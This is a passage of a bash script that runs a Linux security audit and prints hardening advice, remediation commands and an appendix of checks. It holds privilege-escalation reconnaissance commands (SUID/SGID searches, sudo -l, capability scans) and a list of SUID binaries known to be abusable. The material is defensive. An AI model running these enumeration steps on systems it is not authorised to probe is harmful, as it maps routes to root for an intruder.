    echo "    Defaults passwd_timeout=5"
    echo "    Defaults !visiblepw"
    echo ""

    echo "5.2 FILE PERMISSION BEST PRACTICES"
    echo "---------------------------------"
    echo "Critical file permissions:"
    echo "  /etc/passwd: 644  |  sudo chmod 644 /etc/passwd"
    echo "  /etc/shadow: 600  |  sudo chmod 600 /etc/shadow"
    echo "  /etc/group:  644  |  sudo chmod 644 /etc/group"
    echo "  /etc/sudoers: 440 |  sudo chmod 440 /etc/sudoers"
    echo ""

    echo "5.3 REGULAR SECURITY AUDITS"
    echo "--------------------------"
    echo "Weekly audit commands:"
    echo "    SUID/SGID check"
    echo "  find / -perm -4000 -o -perm -2000 2>/dev/null | xargs ls -la"
    echo ""
    echo "    World-writable files"
    echo "  find / -perm -0002 ! -type l 2>/dev/null | xargs ls -la"
    echo ""
    echo "    User-owned system files"
    echo "  find /etc /usr /bin /sbin -type f -user \$(whoami) 2>/dev/null"
    echo ""

    echo "5.4 AUTOMATED MONITORING"
    echo "-----------------------"
    echo "Create monitoring script (/usr/local/bin/security_audit.sh):"
    echo "  #!/bin/bash"
    echo "  logger \"Security Audit: Checking SUID files\""
    echo "  find / -perm -4000 2>/dev/null > /var/log/suid_audit.log"
    echo "  find / -perm -0002 ! -type l 2>/dev/null > /var/log/ww_audit.log"
    echo ""
    echo "Add to crontab:"
    echo "  0 2 * * 1 /usr/local/bin/security_audit.sh"
    echo ""
}

# ---------------------------
# Appendix
# ---------------------------
generate_appendix() {
    echo "A. USEFUL SECURITY COMMANDS"
    echo "--------------------------"
    echo "System Information:"
    echo "  uname -a                      Kernel version"
    echo "  sudo --version                Sudo version"
    echo "  id                            Current user privileges"
    echo "  sudo -l                       Sudo permissions"
    echo ""

    echo "File Permission Checks:"
    echo "  find / -perm -4000 2>/dev/null            SUID files"
    echo "  find / -perm -2000 2>/dev/null            SGID files"
    echo "  find / -perm -0002 ! -type l 2>/dev/null # World-writable"
    echo "  getcap -r / 2>/dev/null                   Capabilities"
    echo ""

    echo "Network Security:"
    echo "  netstat -tulpn                Listening services"
    echo "  ss -tulpn                     Alternative to netstat"
    echo "  ps aux | grep root            Root processes"
    echo ""

    echo "B. COMMON EXPLOIT PREVENTION"
    echo "---------------------------"
    echo "Dangerous SUID Binaries to Monitor:"
    echo "  nmap, vim, find, bash, more, less, nano"
    echo "  awk, sed, cp, mv, curl, wget"
    echo ""

    echo "C. QUICK REMEDIATION COMMANDS"
    echo "---------------------------"
    echo "Remove SUID: sudo chmod u-s /path/to/binary"
    echo "Remove SGID: sudo chmod g-s /path/to/binary"
    echo "Remove world-writable: sudo chmod o-w /path/to/file"
    echo "Set proper ownership: sudo chown root:root /path/to/file"
    echo ""
}

# ---------------------------
# Modified Main Execution
# ---------------------------
main() {
    local generate_report=false
    local report_file=""

    # Parse command line arguments
    while [[ $# -gt 0 ]]; do
        case $1 in
            --report)
                generate_report=true
                if [[ -n "$2" && "$2" != --* ]]; then
                    report_file="$2"
                    shift
                else
                    report_file="kernel_ascent_report_$(date +%Y%m%d_%H%M%S).pdf"
                fi
                shift
                ;;
            *)
                echo "Unknown option: $1"
                echo "Usage: $0 [--report [filename]]"
                exit 1
                ;;
        esac
    done

    # Execute the security audit
    print_title_banner
    print_basic_system_info
    check_privileged_binaries
    check_abnormal_permissions
    search_special_files_by_regex

    # Generate report if requested
    if [[ "$generate_report" == true ]]; then
        if [[ -z "$report_file" ]]; then
            report_file="kernel_ascent_report_$(date +%Y%m%d_%H%M%S).pdf"
        fi

        # If no extension provided, default to PDF
        if [[ "$report_file" != *.pdf && "$report_file" != *.txt.gz ]]; then
            report_file="${report_file}.pdf"
        fi
        generate_pdf_report "$report_file"
    fi
}

main "$@"
